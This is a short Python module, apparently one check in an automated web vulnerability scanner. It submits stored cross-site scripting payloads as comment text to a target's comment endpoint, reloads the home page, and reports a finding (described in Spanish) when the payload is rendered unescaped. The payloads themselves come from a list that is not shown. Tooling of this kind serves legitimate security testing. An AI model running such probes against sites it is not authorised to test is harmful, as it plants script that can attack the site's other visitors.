from attacks._reflect import reflect_executable

KEY = "xss_stored"
SHARED_SESSION = False


def run(attacker):
    attacker._start_clock()
    payloads = attacker.payloads(KEY)
    url = f"{attacker.base_url}/comment/1"
    view_url = f"{attacker.base_url}/page/home"
    for payload in payloads:
        r = attacker._post(url, data={
            "author_name": "tester", "author_email": "t@example.com",
            "content": payload,
        })
        if r is None:
            continue
        view = attacker._get(view_url)
        if view is not None and payload in view.text:
            executable = reflect_executable(view.text, payload)
            return attacker._ok(
                KEY, url, payload=payload,
                snippet="Payload reflejado sin escapar al renderizar.",
                description="El comentario se almacena tal cual y se sirve con |safe.",
                evidence={"reflected_at": view_url,
                          "payload_length": len(payload),
                          "executable_context": executable},
                confidence="high" if executable else "medium",
            )
    return attacker._fail(KEY, url, payload=payloads[0])
